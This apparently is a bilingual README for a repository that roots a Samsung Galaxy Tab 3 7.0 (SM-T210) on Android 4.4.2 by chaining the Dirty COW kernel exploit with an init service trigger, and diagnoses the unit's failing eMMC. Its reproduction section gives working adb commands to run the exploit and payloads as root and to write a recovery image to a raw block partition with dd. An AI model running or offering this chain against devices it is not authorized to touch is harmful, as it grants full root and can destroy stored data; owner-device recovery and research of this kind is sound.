# SM-T210 (lt02wifi) — root real en Android 4.4.2 sin Odin ni recovery

![Device](https://img.shields.io/badge/Device-Samsung%20Galaxy%20Tab%203%207.0%20SM--T210-blue)
![Android](https://img.shields.io/badge/Android-4.4.2%20KOT49H.T210XXBPA1-green)
![CVE](https://img.shields.io/badge/CVE--2016--5195-Dirty%20COW-red)
![SELinux](https://img.shields.io/badge/SELinux-Enforcing%20%E2%86%92%20unconfineddomain-orange)
![TWRP](https://img.shields.io/badge/TWRP-2.8.1.0%20r5-brightgreen)
![License](https://img.shields.io/badge/License-MIT-lightgrey)

> **ES** — Cómo se obtuvo **root real (`uid=0`)** en una Galaxy Tab 3 7.0 WiFi con
> Android 4.4.2, build `user_low_ship`, SELinux *Enforcing*, **sin Odin, sin
> recovery personalizado y sin desbloquear el bootloader**: Dirty COW para
> sobrescribir `/system/bin/dumpstate` y `ctl.start dumpstate` para que `init` lo
> ejecute como root dentro de `unconfineddomain`. Incluye el TWRP 2.8.1.0
> compilado con el kernel stock exacto y el diagnóstico de por qué esta unidad
> concreta no puede retener nada en su eMMC.
>
> **EN** — How to get **real root (`uid=0`)** on a Galaxy Tab 3 7.0 WiFi running
> Android 4.4.2 (`user_low_ship`, SELinux *Enforcing*) **without Odin, without a
> custom recovery and without unlocking the bootloader**: Dirty COW to overwrite
> `/system/bin/dumpstate`, then `ctl.start dumpstate` so `init` executes it as root
> inside `unconfineddomain`. Ships a TWRP 2.8.1.0 built against the exact stock
> kernel, plus the diagnosis of why this specific unit cannot persist anything to
> its eMMC.

## TL;DR

| | |
|---|---|
**Dispositivo** | Samsung Galaxy Tab 3 7.0 WiFi · `SM-T210` · `lt02wifi` · SoC Marvell PXA988 |
**Firmware** | `KOT49H.T210XXBPA1` · kernel `3.4.5-6996401` · `user_low_ship` |
**Root** | ✅ `uid=0`, dominio `u:r:init:s0`, sin flashear nada |
**Recovery** | ✅ TWRP 2.8.1.0 compilado (`dist/recovery-TWRP-2.8.1.0-lt02wifi-r5.img`) |
**Instalar ROM** | ❌ imposible en esta unidad: la eMMC no programa bloques |

## La cadena

```
┌──────────────────────────────────────────────────────────────────────┐
│ 1. dirtycow3 (CVE-2016-5195)                                         │
│    carrera de 2 hilos: madvise(MADV_DONTNEED) + write(/proc/self/mem)│
│    objetivo: /system/bin/dumpstate   (50.516 B, 0755, binario real)  │
└───────────────────────────────┬──────────────────────────────────────┘
                                │  página modificada en el page cache
┌───────────────────────────────▼──────────────────────────────────────┐
│ 2. setprop ctl.start dumpstate                                       │
│    control_perms[] del binario init permite a AID_SHELL controlarlo  │
└───────────────────────────────┬──────────────────────────────────────┘
                                │  init hace fork+exec como root
┌───────────────────────────────▼──────────────────────────────────────┐
│ 3. service dumpstate  →  sin `user`  →  uid 0                        │
│    sin type_transition init → dumpstate_exec                         │
│    ⇒ el proceso se queda en u:r:init:s0                              │
└───────────────────────────────┬──────────────────────────────────────┘
                                │  init ∈ unconfineddomain
┌───────────────────────────────▼──────────────────────────────────────┐
│ 4. allow unconfineddomain dev_type:blk_file write                    │
│    type block_device, dev_type  ⇒  acceso a /dev/block/mmcblk0p10    │
└──────────────────────────────────────────────────────────────────────┘
```

Evidencia real del payload ejecutado en el equipo:

```
ctx=u:r:init:s0
euid=0
img_fd=3
p10_fd=4
escritos=7294976
FIN
```

## Por qué funciona

En Android 4.4 los permisos de propiedades **no** los decide SELinux sino una tabla
en `init`: `property_perms[]` compara el **uid** del llamante. Por eso
`setprop persist.sys.*` falla como `shell` aunque `shell` sea
`unconfineddomain` — el bloqueo es de uid, no de política.

Pero `check_control_perms()` es distinto: consulta `control_perms[]`, donde
`dumpstate` está autorizado para `AID_SHELL`. Es decir, **el shell puede arrancar
un servicio root**, y `dumpstate` no declara `user` ni tiene transición de
dominio, así que hereda el contexto de `init` (que es `unconfineddomain`).

La conclusión práctica: en este firmware, la superficie de ataque realista no son
las propiedades de sistema, sino **los servicios `disabled` que el shell puede
arrancar**.

## Reproducir

```bash
# 1. herramientas
adb push dist/dirtycow3_arm /data/local/tmp/dirtycow3
adb push dist/root_exec    /data/local/tmp/root_exec
adb push dist/cmd.sh       /data/local/tmp/cmd.sh
adb shell chmod 755 /data/local/tmp/dirtycow3 /data/local/tmp/root_exec /data/local/tmp/cmd.sh

# 2. sobrescribir el binario en RAM y disparar el servicio
adb shell /data/local/tmp/dirtycow3 /system/bin/dumpstate /data/local/tmp/root_exec 120
adb shell setprop ctl.stop dumpstate
adb shell setprop ctl.start dumpstate

# 3. resultado (cmd.sh se ejecuta como root)
adb shell /system/bin/sleep 8
adb pull /data/local/tmp/cmd.out
```

`root_exec` lanza `/system/bin/sh /data/local/tmp/cmd.sh` con `setuid(0)`; edita
ese script para ejecutar lo que necesites como root. Todo vive en **RAM**: el
primer reinicio devuelve `dumpstate` a su estado original.

Para el recovery, con root activo:

```bash
adb push dist/recovery-TWRP-2.8.1.0-lt02wifi-r5.img /data/local/tmp/twrp.img
adb shell /data/local/tmp/dirtycow3 /system/bin/dumpstate /data/local/tmp/root_exec 120
adb shell setprop ctl.start dumpstate   # cmd.sh hace: dd if=twrp.img of=/dev/block/mmcblk0p10
adb reboot recovery
```

## Vectores descartados (con el dato que lo demuestra)

| Vector | Por qué no |
|---|---|
`persist.sys.*`, `ro.*` por `setprop` | `property_perms[]` exige `AID_SYSTEM` o es inmutable |
`service.adb.root` → `restart adbd` | el trigger solo existe en `init_charging.rc` y `lpm.rc`, no importados en arranque normal |
`/sbin/adbd` (servicio root) | `ls /sbin` → *Permission denied*, no se puede `mmap` |
`core_pattern` | vale `core`, no `\|/system/bin/debuggerd` |
`/data/local.prop` | el binario `init` no contiene esa cadena |
`run-as` | `-rwxr-x--- root shell`, **sin setuid** |
`service console /system/bin/sh` | depende de `ro.debuggable=1` |
`/system/bin/umount` (exec desde init) | es symlink a `toolbox`; sobrescribirlo rompe todos los applets |
`mainlog` / `radiolog` | `user radio`, sin acceso a `blk_file` |
`fsck_msdos` vía vold | requiere microSD |
`sgdisk`, `mkdosfs` | no existen en este firmware |

## Diagnóstico de la eMMC

La unidad estudiada no puede instalar recovery ni ROM porque su memoria está
agotada. Evidencia:

| Prueba | Resultado |
|---|---|
CSD | `d02701320f5903fff6dbffef8e406000` → byte 14 = `0x60` → **`PERM_WRITE_PROTECT=1`** (sana: `0x40`) |
Odin a p9/p10 | `RES OK`, `succeed 1`, y el contenido **no cambia** (probado con marcadores en `boot.img`) |
`dd` desde root a p10 | 7.294.976 B escritos, relectura inmediata con MD5 distinto **y variable entre intentos** |
Velocidad de relectura | 4 KB en 21 ms (195 KB/s) frente a 33 MB/s de escritura → reintentos del driver MMC |
`/data` | se pierde completo en cada reinicio |

Conclusión: solo cambio de eMMC (reballing) o de placa base. Los respaldos que
importan son `p6` (EFS: IMEI/MAC) y `p12` (NVM), y se pierden en el primer
reinicio — hay que sacarlos al PC en el mismo arranque.

## Estructura

```
.build/   fuentes y utilidades
          dirtycow{,2,3}.c   variantes del exploit (solo la de 2 hilos gana)
          root_exec.c        payload que ejecuta /data/local/tmp/cmd.sh como root
          root_payload{,2}.c payloads de dd con verificacion
          setprop2.c         cliente directo de property_service (fallback)
          patch_ramdisk.py   parseo/reescritura de cpio newc y del boot image
          build_r3.py build_r5.py build_marker.py build_odintest.py
dist/     artefactos listos para usar
          dirtycow3_arm root_exec root_payload{,2} setprop2 su_payload
          cmd.sh cmd2.sh chunks.sh flash_twrp.sh norestore.sh
          recovery-TWRP-2.8.1.0-lt02wifi-r5.img   (7.294.976 B)
          SHA256SUMS.txt
AGENTS.md notas de las revisiones y del diagnostico
```

## Créditos y licencia

- **Dirty COW** — CVE-2016-5195, descubierto por Phil Oester; publicación original
  de la técnica por *timwr / cubeundcube* y el PoC de referencia de la comunidad.
- **TWRP** — Team Win Recovery Project, GPLv3. La imagen de `dist/` es una
  compilación para `lt02wifi` que **contiene el kernel stock de Samsung**; ambas
  partes conservan sus licencias originales.
- **Este repositorio** (scripts, payloads, documentación) — MIT, ver `LICENSE`.

Trabajo realizado sobre un equipo propio con fines de diagnóstico y recuperación.
No se incluye ningún dato de identidad del dispositivo.
